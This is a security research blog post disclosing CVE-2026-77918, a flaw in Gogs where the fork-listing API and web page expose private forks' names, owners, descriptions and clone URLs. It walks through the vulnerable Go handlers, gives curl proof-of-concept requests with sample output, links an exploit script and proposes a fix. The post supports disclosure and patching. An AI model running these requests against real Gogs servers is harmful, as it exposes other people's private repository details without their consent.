---
title: "Private Repository Metadata Exposure via Fork Listing in Gogs (CVE-2026-77918)"
date: 2026-12-07
categories: ["Blog"]
tags: ["Gogs", "Access Control", "Information Disclosure", "Web Security", "Research", "CVE-2026-77918"]
author: "z3r0s"
draft: false
---

## A private fork is a promise

Forks are public by nature and nobody thinks twice about that. The moment the
assumption changes is when someone forks a public project and flips their copy to
private: a company holding internal modifications to an open source tool, or a
developer who wants their experiments kept to themselves. From that point the
fork is a private repository, and the whole point of a private repository is that
people who were not invited cannot see it exists. Gogs breaks that promise on the
single page whose only job is to list forks.

This is the finding that was later assigned CVE-2026-77918. What follows is how it
turned up, starting from nothing and ending at a working exploit.

## Starting at the data

When I audit a feature that returns a list of things, the first place I look is
the query that produces the list, not the handler that serves it. Access control
that is absent at the data source is usually absent everywhere downstream, and
starting at the query tells me immediately whether filtering is even possible.

The forks come from `GetForks()`, so that is where I began:

```
grep -rn "GetForks" internal/
```

The implementation at `internal/database/repo.go:2626` is a flat lookup with no
notion of a viewer:

```go
func (r *Repository) GetForks() ([]*Repository, error) {
    forks := make([]*Repository, 0, r.NumForks)
    if err := x.Find(&forks, &Repository{ForkID: r.ID}); err != nil {
        return nil, err
    }
    return forks, nil
}
```

A query like this cannot filter by access because it does not know who is asking.
That is acceptable only if every caller trims the result afterward. So the audit
reduced to one question: does anything downstream drop the forks the requester is
not allowed to see?

## Walking outward to the callers

Two things call `GetForks()`, the API handler and the web handler, and both fail
the question in their own way.

The API handler `listForks` (`internal/route/api/v1/repo_repo.go:361`) looked
promising at first, because it does compute a per-user access mode for each fork:

```go
func listForks(c *context.APIContext) {
    forks, err := c.Repo.Repository.GetForks()
    // ...
    for i := range forks {
        // accessMode for THIS caller is computed here ...
        apiForks[i] = toRepository(forks[i],
            &types.RepositoryPermission{
                Admin: accessMode >= database.AccessModeAdmin,
                Push:  accessMode >= database.AccessModeWrite,
                Pull:  true, // ... and then hardcoded regardless of access
            })
    }
    c.JSONSuccess(&apiForks)
}
```

It computes exactly the value it would need to make the decision, and then never
uses that value to decide anything. Every fork is appended to the response, and
on top of that `Pull` is hardcoded to true for all of them. A value that is
computed and then ignored is one of the most dependable tells in access control
review. It means someone started to do the right thing and never finished wiring
it in.

The web handler `Forks` (`internal/route/repo/view.go:338`) does not even make the
gesture. It passes the full list straight to the template, and the route carries
no authentication requirement, so a logged out visitor gets the same leak:

```go
func Forks(c *context.Context) {
    forks, err := c.Repo.Repository.GetForks()
    c.Data["Forks"] = forks   // no filtering, and no auth on this route
    c.Success(FORKS)
}
```

## From a read bug to an exploit

The step from understanding to exploitation was short here, because there is
nothing to bypass. You ask, and the server tells you.

The only precondition is being able to see the public parent repository, which
for a public repo is everyone. Through the API, any account at all lists the forks
and reads each private fork's name, owner, description, and git, http, and ssh
clone URLs. Through the web page, not even an account is required. The hardcoded
`pull: true` in the API response is a small additional insult, since it tells the
caller they can pull a repository they cannot actually access.

What leaks is precisely the information people make a repository private to keep:
an internal project codename, a client's name sitting in a description, or simply
the fact that a particular user or organization is quietly maintaining a private
branch of a public tool.

## Proof of concept

Tested on Gogs 0.14.3 (latest stable release). `testadmin` owns the public
`test-repo` and a private fork named `secret-fork`. `regularuser` is not a
collaborator on the fork and should have no idea it exists.

List the forks through the API as the unprivileged user:

```bash
curl -s -H "Authorization: token <regularuser-token>" \
  "http://TARGET:3000/api/v1/repos/testadmin/test-repo/forks"
```

```json
[{
  "id": 5,
  "owner": {"id": 1, "username": "testadmin"},
  "name": "secret-fork",
  "full_name": "testadmin/secret-fork",
  "description": "This is a secret internal fork",
  "private": true,
  "clone_url": "http://TARGET:3000/testadmin/secret-fork.git",
  "ssh_url": "git@TARGET:testadmin/secret-fork.git",
  "permissions": {"admin": false, "push": false, "pull": true}
}]
```

Now confirm the web forks page leaks the same thing with no credentials at all:

```bash
curl -s "http://TARGET:3000/testadmin/test-repo/forks" | grep secret-fork
# <a href="/testadmin/secret-fork">secret-fork</a>
```

A ready-to-run version that checks both paths and flags every exposed private fork is published at [github.com/z3r0s6/CVE-2026-77918](https://github.com/z3r0s6/CVE-2026-77918) as `exploit.py`:

```bash
python3 exploit.py http://TARGET:3000 testadmin test-repo --token <regularuser-token>
```

## Impact

Any user, and any anonymous visitor on the web page, can discover the private
forks of a public repository and read their metadata: the private repository name,
which often carries project, client, or codename information, the description, the
owner, and working clone URLs over git, http, and ssh. The misleading `pull: true`
can also nudge a caller toward follow up access attempts.

The realistic cases are the ones that sting. A company that privately forks an
open source project to hold proprietary changes, or an individual who forks a
public repo and makes their copy private, both expose the existence and details of
that private work to everyone who can view the public parent.

## Fix

Filter forks by the caller's access before returning them. The API handler already
computes the access mode per fork, so it should skip any fork the caller cannot see
rather than appending it, and report real permissions instead of a hardcoded
`pull: true`. The web `Forks` handler needs the same treatment, and because it runs
without authentication it must drop every private fork for anonymous and
unauthorized viewers. Performing the filtering once inside `GetForks()`, with the
viewer passed in, closes both callers at the source.
